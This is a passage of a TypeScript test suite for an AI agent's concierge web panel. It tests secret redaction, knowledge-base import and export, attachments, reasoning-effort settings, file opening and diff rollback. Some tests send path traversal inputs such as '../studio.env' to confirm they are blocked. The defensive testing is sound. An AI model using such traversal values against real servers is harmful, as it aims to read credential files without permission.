      const item2 = (add2.body as { item: { id: string } }).item

      // Global search includes kind === 'kb'
      const searchRes = await call('/concierge/search?q=' + encodeURIComponent('缓存改造') + '&scope=current&workspaceId=ws-1', 'GET')
      expect(searchRes.status).toBe(200)
      expect((searchRes.body as { hits: { kind: string; id: string }[] }).hits.some(h => h.kind === 'kb' && h.id === item1.id)).toBe(true)

      // Single-item AI organize: scrubs secret before sending to LLM and preserves rawContent
      let sentPromptBody = ''
      globalThis.fetch = (async (_url: unknown, init?: RequestInit) => {
        sentPromptBody = String(init?.body ?? '')
        return new Response(JSON.stringify({
          choices: [{
            message: {
              content: JSON.stringify({
                title: '缓存 LRU 改造方案',
                summary: '用 LRU 替代无界 Map 避免内存增长',
                content: '## 核心结论\n- 采用 LRU 缓存替代普通 Map\n- 设定容量上限',
                suggestedTags: ['架构实践'],
              }),
            },
          }],
        }), { status: 200, headers: { 'content-type': 'application/json' } })
      }) as typeof fetch

      const orgSingle = await call('/concierge/kb/organize', 'POST', { mode: 'single', id: item1.id })
      expect(orgSingle.status).toBe(200)
      expect(sentPromptBody).not.toContain('sk-secret-1234567890abcdef')
      expect(sentPromptBody).toContain('[REDACTED_API_KEY]')
      const organized1 = (orgSingle.body as { item: { title: string; organized: boolean; rawContent: string; tags: string[] } }).item
      expect(organized1.title).toBe('缓存 LRU 改造方案')
      expect(organized1.organized).toBe(true)
      expect(organized1.rawContent).toContain('原始零散日志')
      expect(organized1.tags).toEqual(['好方案', '性能优化', '架构实践'])

      // Batch AI organize creates a new synthesized entry while keeping originals
      const orgBatch = await call('/concierge/kb/organize', 'POST', { mode: 'batch', ids: [item1.id, item2.id], workspaceId: 'ws-1' })
      expect(orgBatch.status).toBe(200)
      expect((orgBatch.body as { sourceCount: number; item: { organized: boolean; tags: string[] } }).sourceCount).toBe(2)
      expect((orgBatch.body as { item: { organized: boolean; tags: string[] } }).item.tags).toContain('AI汇总')

      // On-demand referencing via /concierge/send: includes item1 (allowReference=true), skips item2 (allowReference=false), keeps user prompt first!
      const sendRes = await call('/concierge/send', 'POST', {
        channelId: 'ch-1',
        text: '请参考我留存的缓存方案实现新模块',
        kbItemIds: [item1.id, item2.id],
      })
      expect(sendRes.status).toBe(200)
      const inbox = JSON.parse(readFileSync(join(dropDir, 'inbox.jsonl'), 'utf8').trim()) as { text: string; meta?: { referencedKb?: { id: string }[] } }
      expect(inbox.text.slice(0, 600)).toContain('请参考我留存的缓存方案实现新模块')
      expect(inbox.text).toContain('<referenced-knowledge')
      expect(inbox.text).toContain('缓存 LRU 改造方案')
      expect(inbox.text).not.toContain('仅个人留档，不应被注入对话')
      expect(inbox.meta?.referencedKb?.map(k => k.id)).toEqual([item1.id])

      // Restore raw original restores unedited text
      const restored = await call('/concierge/kb', 'POST', { action: 'restore-raw', id: item1.id })
      expect(restored.status).toBe(200)
      expect((restored.body as { item: { organized: boolean; content: string } }).item.organized).toBe(false)
      expect((restored.body as { item: { content: string } }).item.content).toContain('原始零散日志')

      // Batch 2 (#3): KB export (Markdown & JSON backup with zero secrets) + idempotent import
      const expJson = await call('/concierge/kb/export?format=json&includeMemory=1', 'GET')
      expect(expJson.status).toBe(200)
      expect(JSON.stringify(expJson.body)).not.toContain('sk-pkb-test-123456')
      const backupPayload = expJson.body as { kbItems: { id: string }[] }
      expect(backupPayload.kbItems.length).toBeGreaterThanOrEqual(2)

      const impDup = await call('/concierge/kb/import', 'POST', backupPayload)
      expect(impDup.status).toBe(200)
      expect(impDup.body).toMatchObject({ ok: true, importedKb: 0 })
      expect((impDup.body as { skippedKb: number }).skippedKb).toBeGreaterThanOrEqual(2)

      const impFresh = await call('/concierge/kb/import', 'POST', {
        kbItems: [{ title: '导入的新笔记', content: '跨设备迁移成功', tags: ['迁移'] }],
      })
      expect(impFresh.status).toBe(200)
      expect(impFresh.body).toMatchObject({ ok: true, importedKb: 1 })

      // Batch 4 (#1): Image & text attachment upload, safe fetch, path traversal block, and send with empty text
      const tinyPngB64 = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg=='
      const upImg = await call('/concierge/upload', 'POST', {
        name: 'bug-screen.png',
        mimeType: 'image/png',
        dataBase64: `data:image/png;base64,${tinyPngB64}`,
      })
      expect(upImg.status).toBe(200)
      const imgAtt = (upImg.body as { attachment: { id: string; kind: string; url: string } }).attachment
      expect(imgAtt.kind).toBe('image')

      const upTxt = await call('/concierge/upload', 'POST', {
        name: 'error.log',
        mimeType: 'text/plain',
        dataBase64: Buffer.from('Crash log with key sk-leak-1234567890abcdef', 'utf8').toString('base64'),
      })
      expect(upTxt.status).toBe(200)
      const txtAtt = (upTxt.body as { attachment: { id: string; kind: string; redactedCount: number } }).attachment
      expect(txtAtt.kind).toBe('text')
      expect(txtAtt.redactedCount).toBe(1)

      // Path traversal attempt on /concierge/attachment must return 404
      const badAttHandler = routes.get('/concierge/attachment')!
      let badAttStatus = 200
      await Promise.resolve(badAttHandler(
        { method: 'GET', url: '/concierge/attachment?id=../studio.env', headers: { host: '127.0.0.1:3086' } },
        { writeHead: (c: number) => { badAttStatus = c }, end: () => {} },
      ))
      expect(badAttStatus).toBe(404)

      const sendAtt = await call('/concierge/send', 'POST', {
        channelId: 'ch-1',
        text: '',
        attachments: [
          { id: imgAtt.id, kind: 'image', name: 'bug-screen.png' },
          { id: txtAtt.id, kind: 'text', name: 'error.log' },
        ],
      })
      expect(sendAtt.status).toBe(200)
      const lines = readFileSync(join(dropDir, 'inbox.jsonl'), 'utf8').trim().split('\n').map(l => JSON.parse(l) as { text: string; meta?: { attachments?: { id: string }[] } })
      const lastMsg = lines.at(-1)!
      expect(lastMsg.text).toContain('<attached-images')
      expect(lastMsg.text).toContain('<uploaded-files')
      expect(lastMsg.text).not.toContain('sk-leak-1234567890abcdef')
      expect(lastMsg.meta?.attachments?.map(a => a.id)).toEqual([imgAtt.id, txtAtt.id])
    } finally {
      globalThis.fetch = origFetch
      await ctx.fiber.dispose()
      if (prevEnvFile === undefined) delete process.env.DSH_SUPERAGENT_ENV_FILE
      else process.env.DSH_SUPERAGENT_ENV_FILE = prevEnvFile
      rmSync(dir, { recursive: true, force: true })
    }
  })
})

describe('live assistant-stream feedback and reasoning effort configuration', () => {
  it('accumulates streaming thinking deltas, tool steps, draft text, and tail-clamps cleanly', () => {
    const target = { scope: 'master' as const }
    const labels = { read: '正在读取文件', orchestrator_route: '正在决策派单' }
    let pulse = applyAssistantStreamFrame(undefined, target, { type: 'start', attemptId: 'master:1' }, labels, 1000) ?? undefined
    expect(pulse).toMatchObject({ scope: 'master', status: 'running', phase: 'thinking', startedAt: 1000 })

    pulse = applyAssistantStreamFrame(pulse, target, { type: 'chunk', chunk: { type: 'reasoning-delta', index: 0, text: '先检查仓库结构' } }, labels, 1100) ?? undefined
    pulse = applyAssistantStreamFrame(pulse, target, { type: 'chunk', chunk: { type: 'reasoning-delta', index: 0, text: '\n再决定是否派单' } }, labels, 1200) ?? undefined
    expect(pulse?.thinking).toContain('先检查仓库结构')
    expect(pulse?.thinking).toContain('再决定是否派单')
    expect(pulse?.snippet).toBe('再决定是否派单')
    expect(pulse?.phase).toBe('thinking')

    pulse = applyAssistantStreamFrame(pulse, target, { type: 'chunk', chunk: { type: 'tool-call-delta', index: 1, id: 'tc1', name: 'read', argumentsDelta: '' } }, labels, 1300) ?? undefined
    expect(pulse?.phase).toBe('tool')
    expect(pulse?.tools).toEqual([{ id: 'tc1', name: 'read', label: '正在读取文件', done: false }])

    pulse = applyAssistantStreamFrame(pulse, target, {
      type: 'chunk',
      chunk: { type: 'block-end', index: 1, block: { type: 'tool-call', id: 'tc1', name: 'read', input: { path: 'src/index.ts' } } },
    }, labels, 1400) ?? undefined
    expect(pulse?.action).toBe('正在读取文件：src/index.ts')
    expect(pulse?.tools?.[0]?.detail).toBe('src/index.ts')

    pulse = applyAssistantStreamFrame(pulse, target, { type: 'chunk', chunk: { type: 'text-delta', index: 2, text: '已分析完成' } }, labels, 1500) ?? undefined
    expect(pulse?.phase).toBe('answering')
    expect(pulse?.draft).toBe('已分析完成')

    // Tail clamping keeps buffer bounded for very long reasoning streams.
    const huge = '思考行\n'.repeat(1000)
    pulse = applyAssistantStreamFrame(pulse, target, { type: 'chunk', chunk: { type: 'reasoning-delta', index: 0, text: huge } }, labels, 1600) ?? undefined
    expect((pulse?.thinking?.length ?? 0)).toBeLessThanOrEqual(2400)
  })

  it('persists reasoningEffort via /concierge/onboarding, exposes /concierge/model-overrides, streams agent/assistant-stream, and generates boot YAML', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'concierge-live-effort-'))
    const dropDir = join(dir, 'chat')
    mkdirSync(dropDir, { recursive: true })
    const envFile = join(dir, 'studio.env')
    const prevEnvFile = process.env.DSH_SUPERAGENT_ENV_FILE
    process.env.DSH_SUPERAGENT_ENV_FILE = envFile

    const routes = new Map<string, (req: unknown, res: unknown) => unknown>()
    const ctx = new Context()
    const savedBlocks = new Map<string, Record<string, unknown>>([
      ['eval', { mode: 'observe', timeoutSeconds: 120, model: null }],
      ['executor', { model: null, maxWorkers: 3, directory: '', prepare: '', blockedCommands: [] }],
    ])
    const selectedModels: unknown[] = []
    for (const key of ['webServer', 'agents', 'llm', 'orchestrator']) {
      (ctx as unknown as { provide: (name: string) => void }).provide(key)
    }
    ctx.set('webServer' as never, {
      register(entry: { path: string; handler: (req: unknown, res: unknown) => unknown }) {
        routes.set(entry.path, entry.handler)
        return () => { routes.delete(entry.path) }
      },
    } as never)
    ctx.set('agents' as never, {
      get(id: string) {
        return id === 'master-1' ? { id, model: { select: (m: unknown) => selectedModels.push(m) } } : undefined
      },
    } as never)
    ctx.set('llm' as never, {
      async resolveCallConfig(cfg: { provider: string; model: string; reasoningEffort?: string }) {
        return cfg
      },
    } as never)
    ctx.set('orchestrator' as never, {
      masterId: 'master-1',
      epoch: 1,
      machine: { stateDir: dir },
      store: {
        tickets: { list: () => [] },
        settings: () => ({ paused: false, eval: savedBlocks.get('eval'), executor: savedBlocks.get('executor') }),
      },
      settings: {
        block: (name: string) => ({ revision: 1, value: savedBlocks.get(name) ?? {} }),
        save: async (name: string, value: Record<string, unknown>) => { savedBlocks.set(name, value); return { ok: true } },
      },
      models: async () => ({ default: { provider: 'deepseek', model: 'deepseek-reasoner', reasoningEffort: 'low' }, groups: [] }),
    } as never)

    const call = async (path: string, method: 'GET' | 'POST', body?: unknown) => {
      const handler = routes.get(path.split('?')[0]!)
      if (!handler) throw new Error(`No route ${path}`)
      const req = Object.assign(new EventEmitter(), {
        method, url: path,
        headers: { host: '127.0.0.1:3086', 'content-type': 'application/json', 'x-concierge-request': '1' },
      })
      let status = 200
      let out = ''
      const res = { writeHead(code: number) { status = code }, end(chunk?: string) { if (chunk) out += chunk } }
      const pending = Promise.resolve(handler(req, res))
      if (method === 'POST') {
        queueMicrotask(() => {
          if (body !== undefined) req.emit('data', Buffer.from(JSON.stringify(body)))
          req.emit('end')
        })
      }
      await pending
      return { status, body: out ? JSON.parse(out) as Record<string, unknown> : null }
    }

    try {
      applyPanel(ctx, { dropDir, conversation: 'main', sender: 'finch' })

      // 1. Save reasoningEffort via /concierge/onboarding and reject invalid effort
      const badEffort = await call('/concierge/onboarding', 'POST', {
        provider: 'deepseek', model: 'deepseek-reasoner', apiKey: 'sk-test-effort', reasoningEffort: 'turbo',
      })
      expect(badEffort.status).toBe(400)

      const savedOb = await call('/concierge/onboarding', 'POST', {
        provider: 'deepseek', model: 'deepseek-reasoner', apiKey: 'sk-test-effort', reasoningEffort: 'low',
      })
      expect(savedOb.status).toBe(200)
      expect(savedOb.body?.reasoningEffort).toBe('low')
      const gotOb = await call('/concierge/onboarding', 'GET')
      expect(gotOb.body?.reasoningEffort).toBe('low')
      expect(readFileSync(envFile, 'utf8')).toContain('SUPERAGENT_REASONING_EFFORT=low')

      // 2. Override orchestrator (eval) reasoningEffort via /concierge/model-overrides and verify live session update
      const ov = await call('/concierge/model-overrides', 'POST', {
        target: 'eval',
        model: { provider: 'deepseek', model: 'deepseek-reasoner', reasoningEffort: 'minimal' },
      })
      expect(ov.status).toBe(200)
      expect(ov.body).toMatchObject({ ok: true, target: 'eval', appliedLive: true })
      expect((savedBlocks.get('eval') as { model?: unknown }).model).toEqual({
        provider: 'deepseek', model: 'deepseek-reasoner', reasoningEffort: 'minimal',
      })
      expect(selectedModels.at(-1)).toMatchObject({ provider: 'deepseek', model: 'deepseek-reasoner', reasoningEffort: 'minimal' })

      // 3. Emit live DSH `agent/assistant-stream` frames and verify `/concierge/state` exposes `liveActivity` + `serverNow` + `lastMaster`
      ;(ctx as unknown as { emit: (e: string, p: unknown) => void }).emit('agent/assistant-stream', {
        agent: { id: 'master-1', session: { id: 'master-1' } },
        frame: { type: 'start', attemptId: 'master-1:1' },
      })
      ;(ctx as unknown as { emit: (e: string, p: unknown) => void }).emit('agent/assistant-stream', {
        agent: { id: 'master-1', session: { id: 'master-1' } },
        frame: { type: 'chunk', chunk: { type: 'reasoning-delta', index: 0, text: '正在分析用户意图' } },
      })
      const stRunning = await call('/concierge/state', 'GET')
      expect(stRunning.status).toBe(200)
      expect(typeof stRunning.body?.serverNow).toBe('number')
      const liveRunning = stRunning.body?.liveActivity as { master?: { thinking?: string; phase?: string }; serverNow?: number }
      expect(liveRunning.master?.phase).toBe('thinking')
      expect(liveRunning.master?.thinking).toContain('正在分析用户意图')

      ;(ctx as unknown as { emit: (e: string, p: unknown) => void }).emit('agent/status', {
        agent: { id: 'master-1', session: { id: 'master-1' } }, status: 'idle',
      })
      const stDone = await call('/concierge/state', 'GET')
      const liveDone = stDone.body?.liveActivity as { lastMaster?: { thinking?: string; elapsedMs?: number } }
      expect(liveDone.lastMaster?.thinking).toContain('正在分析用户意图')
      expect(typeof liveDone.lastMaster?.elapsedMs).toBe('number')

      // 4. Desktop launcher YAML generation honors SUPERAGENT_REASONING_EFFORT
      const bootMod = await import(pathToFileURL(resolve('desktop/scripts/boot.mjs')).href) as {
        buildOnboardingModelYaml: (env: Record<string, string>, fallback?: Record<string, string>) => string
      }
      const yamlLow = bootMod.buildOnboardingModelYaml({
        SUPERAGENT_PROVIDER: 'deepseek',
        DEEPSEEK_API_KEY: 'sk-test',
        SUPERAGENT_DEFAULT_MODEL: 'deepseek-reasoner',
        SUPERAGENT_REASONING_EFFORT: 'low',
      }, {})
      expect(yamlLow).toContain('reasoning: low')
      expect(yamlLow).toContain('reasoningEffort: low')
      expect(yamlLow).toContain('reasoningEfforts:')
      expect(yamlLow).toContain('off: null')

      const yamlOff = bootMod.buildOnboardingModelYaml({
        SUPERAGENT_PROVIDER: 'deepseek',
        DEEPSEEK_API_KEY: 'sk-test',
        SUPERAGENT_DEFAULT_MODEL: 'deepseek-chat',
        SUPERAGENT_REASONING_EFFORT: 'off',
      }, {})
      expect(yamlOff).toContain('reasoning: off')
      expect(yamlOff).not.toContain('reasoningEffort: off')
      expect(yamlOff).not.toContain('reasoningEfforts:')
    } finally {
      await ctx.fiber.dispose()
      if (prevEnvFile === undefined) delete process.env.DSH_SUPERAGENT_ENV_FILE
      else process.env.DSH_SUPERAGENT_ENV_FILE = prevEnvFile
      rmSync(dir, { recursive: true, force: true })
    }
  })

  it('builds visible Windows Explorer open/reveal args and supports relative/worktree doc open and Studio preview', async () => {
    expect(windowsExplorerTarget('G:\\code\\项目,测试=1\\报告.md')).toBe('file:///G:/code/项目%2C测试%3D1/报告.md')
    expect(nativeOpenSpec('G:\\code\\demo', { platform: 'win32', isDir: true })).toEqual({
      cmd: 'explorer.exe', args: ['file:///G:/code/demo'], windowsHide: false,
    })
    expect(nativeOpenSpec('G:\\code\\demo\\doc.md', { platform: 'win32', reveal: true, isDir: false })).toEqual({
      cmd: 'explorer.exe', args: ['/select,', 'file:///G:/code/demo/doc.md'], windowsHide: false,
    })
    expect(nativeOpenSpec('/tmp/demo/doc.md', { platform: 'darwin', reveal: true, isDir: false })).toEqual({
      cmd: 'open', args: ['-R', '/tmp/demo/doc.md'], windowsHide: true,
    })
    expect(nativeOpenSpec('/tmp/demo/doc.md', { platform: 'linux', reveal: true, isDir: false })).toEqual({
      cmd: 'xdg-open', args: ['/tmp/demo'], windowsHide: true,
    })

    const dir = mkdtempSync(join(tmpdir(), 'concierge-open-doc-'))
    const wsDir = join(dir, 'ws')
    const tkDir = join(dir, 'work', 'tk-1')
    const dropDir = join(dir, 'chat')
    mkdirSync(join(wsDir, 'docs'), { recursive: true })
    mkdirSync(tkDir, { recursive: true })
    mkdirSync(dropDir, { recursive: true })
    const wsDoc = join(wsDir, 'docs', 'summary.md')
    const tkDoc = join(tkDir, 'analysis.md')
    const outsideDoc = join(dir, 'outside.md')
    writeFileSync(wsDoc, '# Summary\n\nAll green.', 'utf8')
    writeFileSync(tkDoc, '# Ticket Analysis\n\nWorktree doc.', 'utf8')
    writeFileSync(outsideDoc, '# Secret', 'utf8')
    writeFileSync(join(dir, 'concierge-store.json'), JSON.stringify({
      workspaces: [{ id: 'ws-1', name: 'WS', dir: wsDir }],
      channels: [{ id: 'ch-1', workspaceId: 'ws-1', kind: 'group', name: 'main', roleIds: [] }],
      roles: [{ id: 'dev', name: '开发', color: '#4e8cf5', prompt: '' }],
    }), 'utf8')

    const routes = new Map<string, (req: unknown, res: unknown) => unknown>()
    const ctx = new Context()
    for (const key of ['webServer', 'orchestrator']) {
      (ctx as unknown as { provide: (name: string) => void }).provide(key)
    }
    ctx.set('webServer' as never, {
      register(entry: { path: string; handler: (req: unknown, res: unknown) => unknown }) {
        routes.set(entry.path, entry.handler)
        return () => { routes.delete(entry.path) }
      },
    } as never)
    ctx.set('orchestrator' as never, {
      epoch: 1,
      machine: { stateDir: dir },
      store: {
        tickets: { list: () => [{ id: 'tk-1', title: '分析任务', execution: { directory: tkDir } }] },
        settings: () => ({ paused: false }),
      },
    } as never)

    const call = async (path: string, method: 'GET' | 'POST', body?: unknown) => {
      const handler = routes.get(path.split('?')[0]!)
      if (!handler) throw new Error(`No route ${path}`)
      const req = Object.assign(new EventEmitter(), {
        method, url: path,
        headers: { host: '127.0.0.1:3086', 'content-type': 'application/json', 'x-concierge-request': '1' },
      })
      let status = 200
      let out = ''
      const res = { writeHead(code: number) { status = code }, end(chunk?: string) { if (chunk) out += chunk } }
      const pending = Promise.resolve(handler(req, res))
      if (method === 'POST') {
        queueMicrotask(() => {
          if (body !== undefined) req.emit('data', Buffer.from(JSON.stringify(body)))
          req.emit('end')
        })
      }
      await pending
      return { status, body: out ? JSON.parse(out) as Record<string, unknown> : null }
    }

    try {
      applyPanel(ctx, { dropDir, conversation: 'main', sender: 'finch' })

      // 1. Open ticket directory (dryRun) uses visible GUI mode on Windows
      const openDir = await call('/concierge/open', 'POST', { ticket: 'tk-1', dryRun: true })
      expect(openDir.status).toBe(200)
      expect(openDir.body).toMatchObject({ ok: true, isDir: true, reveal: false })
      if (process.platform === 'win32') expect(openDir.body?.windowsHide).toBe(false)

      // 2. Reveal relative workspace .md file (dryRun)
      const revealRel = await call('/concierge/open', 'POST', { path: 'docs/summary.md', workspaceId: 'ws-1', reveal: true, dryRun: true })
      expect(revealRel.status).toBe(200)
      expect(revealRel.body).toMatchObject({ ok: true, isDir: false, reveal: true })

      // 3. Reject traversal and outside paths
      const badTrav = await call('/concierge/open', 'POST', { path: '../outside.md', workspaceId: 'ws-1', dryRun: true })
      expect(badTrav.status).toBe(400)
      const badAbs = await call('/concierge/open', 'POST', { path: outsideDoc, dryRun: true })
      expect(badAbs.status).toBe(400)

      // 4. Studio preview reads ticket worktree .md file and allowlisted absolute .md path, while blocking outside files
      const tkPreview = await call('/concierge/studio/file?workspaceId=ws-1&ticket=tk-1&path=analysis.md', 'GET')
      expect(tkPreview.status).toBe(200)
      expect(tkPreview.body?.content).toContain('Worktree doc.')
      expect(tkPreview.body?.ticketId).toBe('tk-1')

      const absPreview = await call('/concierge/studio/file?workspaceId=ws-1&path=' + encodeURIComponent(wsDoc), 'GET')
      expect(absPreview.status).toBe(200)
      expect(absPreview.body?.content).toContain('All green.')
      expect(absPreview.body?.path).toBe('docs/summary.md')

      const blockedPreview = await call('/concierge/studio/file?workspaceId=ws-1&path=' + encodeURIComponent(outsideDoc), 'GET')
      expect(blockedPreview.status).toBe(403)
    } finally {
      await ctx.fiber.dispose()
      rmSync(dir, { recursive: true, force: true })
    }
  })

  it('auto-creates a portable default sandbox workspace with a welcome doc on first desktop boot', async () => {
    const dataDir = mkdtempSync(join(tmpdir(), 'concierge-desktop-ws-'))
    const stateDir = join(dataDir, 'state')
    const dropDir = join(dataDir, 'chat')
    mkdirSync(stateDir, { recursive: true })
    mkdirSync(dropDir, { recursive: true })
    const prevDesktop = process.env.DSH_SUPERAGENT_DESKTOP
    process.env.DSH_SUPERAGENT_DESKTOP = '1'

    const routes = new Map<string, (req: unknown, res: unknown) => unknown>()
    const ctx = new Context()
    for (const key of ['webServer', 'orchestrator']) {
      (ctx as unknown as { provide: (name: string) => void }).provide(key)
    }
    ctx.set('webServer' as never, {
      register(entry: { path: string; handler: (req: unknown, res: unknown) => unknown }) {
        routes.set(entry.path, entry.handler)
        return () => { routes.delete(entry.path) }
      },
    } as never)
    ctx.set('orchestrator' as never, {
      epoch: 1,
      machine: { stateDir },
      store: { tickets: { list: () => [] }, settings: () => ({ paused: false }) },
    } as never)

    try {
      applyPanel(ctx, { dropDir, conversation: 'main', sender: 'finch' })
      const handler = routes.get('/concierge/state')!
      let status = 200
      let out = ''
      await Promise.resolve(handler(
        { method: 'GET', url: '/concierge/state', headers: { host: '127.0.0.1:3086' } },
        { writeHead(code: number) { status = code }, end(chunk?: string) { if (chunk) out += chunk } },
      ))
      expect(status).toBe(200)
      const body = JSON.parse(out) as { workspaces: { id: string; name: string; dir: string }[] }
      const expectedDir = join(dataDir, 'workspace')
      expect(body.workspaces[0]).toMatchObject({ id: 'ws-main', name: '我的工作空间', dir: expectedDir })
      expect(existsSync(join(expectedDir, '欢迎使用.md'))).toBe(true)
    } finally {
      await ctx.fiber.dispose()
      if (prevDesktop === undefined) delete process.env.DSH_SUPERAGENT_DESKTOP
      else process.env.DSH_SUPERAGENT_DESKTOP = prevDesktop
      rmSync(dataDir, { recursive: true, force: true })
    }
  })

  it('reverse-applies unified diff hunks safely and executes non-Git /concierge/rollback without clobbering manual edits', async () => {
    // 1. Pure reverse-patch unit verification (LF, CRLF, deleted file reconstruction, and manual-edit conflict detection)
    const beforeTxt = 'line1\nline2-old\nline3\nline4\n'
    const afterTxt = 'line1\nline2-new\nline2-extra\nline3\nline4\n'
    const hunk = {
      oldStart: 1, oldLines: 4, newStart: 1, newLines: 5,
      lines: [' line1', '-line2-old', '+line2-new', '+line2-extra', ' line3', ' line4'],
    }
    expect(reverseApplyUnifiedHunks(afterTxt, [hunk])).toEqual({ ok: true, restored: beforeTxt })
    expect(reverseApplyUnifiedHunks(afterTxt.replace(/\n/g, '\r\n'), [hunk])).toEqual({
      ok: true, restored: beforeTxt.replace(/\n/g, '\r\n'),
    })
    // Manual edit conflict must NOT clobber user's later changes
    const manuallyEdited = afterTxt.replace('line2-new', 'user-custom-edit')
    expect(reverseApplyUnifiedHunks(manuallyEdited, [hunk]).ok).toBe(false)

    // 2. End-to-end /concierge/rollback dryRun + execute + duplicate guard on non-Git ticket directory
    const dir = mkdtempSync(join(tmpdir(), 'concierge-rollback-'))
    const tkDir = join(dir, 'work', 'tk-rb')
    const dropDir = join(dir, 'chat')
    mkdirSync(tkDir, { recursive: true })
    mkdirSync(dropDir, { recursive: true })
    const docPath = join(tkDir, 'plan.md')
    const createdPath = join(tkDir, 'draft.md')
    const manualPath = join(tkDir, 'manual.md')
    writeFileSync(docPath, afterTxt, 'utf8')
    writeFileSync(createdPath, '# Draft\nhello\n', 'utf8')
    writeFileSync(manualPath, 'user rewrote this manually\n', 'utf8')

    const routes = new Map<string, (req: unknown, res: unknown) => unknown>()
    const ctx = new Context()
    for (const key of ['webServer', 'orchestrator', 'sessionPersistence', 'workspaceChanges']) {
      (ctx as unknown as { provide: (name: string) => void }).provide(key)
    }
    ctx.set('webServer' as never, {
      register(entry: { path: string; handler: (req: unknown, res: unknown) => unknown }) {
        routes.set(entry.path, entry.handler)
        return () => { routes.delete(entry.path) }
      },
    } as never)
    ctx.set('sessionPersistence' as never, {
      async open() {
        let done = false
        return {
          async read() {
            if (done) return { events: [] }
            done = true
            return { events: [{ type: 'workspace/changes', seq: 7, time: Date.now(), data: {} }] }
          },
          async [Symbol.asyncDispose]() {},
        }
      },
    } as never)
    ctx.set('workspaceChanges' as never, {
      summary(sid: string, seq: number) {
        if (sid !== 'worker-tk-rb' || seq !== 7) return undefined
        return {
          turn: 1, cwd: tkDir, total: 3, added: 5, deleted: 1,
          files: [
            { path: 'plan.md', display: 'plan.md', added: 2, deleted: 1 },
            { path: 'draft.md', display: 'draft.md', added: 2, deleted: 0 },
            { path: 'manual.md', display: 'manual.md', added: 1, deleted: 0 },
          ],
        }
      },
      async diff(_sid: string, _seq: number, index: number) {
        if (index === 0) return { kind: 'text', path: 'plan.md', display: 'plan.md', before: true, after: true, hunks: [hunk] }
        if (index === 1) {
          return {
            kind: 'text', path: 'draft.md', display: 'draft.md', before: false, after: true,
            hunks: [{ oldStart: 0, oldLines: 0, newStart: 1, newLines: 2, lines: ['+# Draft', '+hello'] }],
          }
        }
        return {
          kind: 'text', path: 'manual.md', display: 'manual.md', before: true, after: true,
          hunks: [{ oldStart: 1, oldLines: 1, newStart: 1, newLines: 1, lines: ['-orig', '+agent-edit'] }],
        }
      },
    } as never)
    ctx.set('orchestrator' as never, {
      epoch: 1,
      machine: { stateDir: dir },
      inFlight: () => [],
      store: {
        tickets: { list: () => [{ id: 'tk-rb', title: '改文档', assignments: [], execution: { directory: tkDir } }] },
        settings: () => ({ paused: false }),
      },
    } as never)

    const call = async (path: string, method: 'GET' | 'POST', body?: unknown) => {
      const handler = routes.get(path.split('?')[0]!)
      if (!handler) throw new Error(`No route ${path}`)
      const req = Object.assign(new EventEmitter(), {
        method, url: path,
        headers: { host: '127.0.0.1:3086', 'content-type': 'application/json', 'x-concierge-request': '1' },
      })
      let status = 200
      let out = ''
      const res = { writeHead(code: number) { status = code }, end(chunk?: string) { if (chunk) out += chunk } }
      const pending = Promise.resolve(handler(req, res))
      if (method === 'POST') {
        queueMicrotask(() => {
          if (body !== undefined) req.emit('data', Buffer.from(JSON.stringify(body)))
          req.emit('end')
        })
      }
      await pending
      return { status, body: out ? JSON.parse(out) as Record<string, unknown> : null }
    }

    try {
      applyPanel(ctx, { dropDir, conversation: 'main', sender: 'finch' })

      const diffBefore = await call('/concierge/diff?ticket=tk-rb', 'GET')
      expect(diffBefore.status).toBe(200)
      expect(diffBefore.body).toMatchObject({ git: false, canRollback: true, rolledBack: false })

      const dry = await call('/concierge/rollback', 'POST', { ticket: 'tk-rb', dryRun: true })
      expect(dry.status).toBe(200)
      expect(dry.body).toMatchObject({ ok: true, dryRun: true, git: false, restored: ['plan.md'], deleted: ['draft.md'] })
      expect((dry.body?.skipped as { path: string }[]).map(s => s.path)).toEqual(['manual.md'])
      // dryRun must not modify disk
      expect(readFileSync(docPath, 'utf8')).toBe(afterTxt)
      expect(existsSync(createdPath)).toBe(true)

      const run = await call('/concierge/rollback', 'POST', { ticket: 'tk-rb' })
      expect(run.status).toBe(200)
      expect(run.body).toMatchObject({ ok: true, dryRun: false, restored: ['plan.md'], deleted: ['draft.md'] })
      expect(readFileSync(docPath, 'utf8')).toBe(beforeTxt)
      expect(existsSync(createdPath)).toBe(false)
      expect(readFileSync(manualPath, 'utf8')).toBe('user rewrote this manually\n')

      const diffAfter = await call('/concierge/diff?ticket=tk-rb', 'GET')
      expect(diffAfter.body).toMatchObject({ canRollback: false, rolledBack: true })

      const dup = await call('/concierge/rollback', 'POST', { ticket: 'tk-rb' })
      expect(dup.status).toBe(400)
    } finally {
      await ctx.fiber.dispose()
      rmSync(dir, { recursive: true, force: true })
    }
  })
})
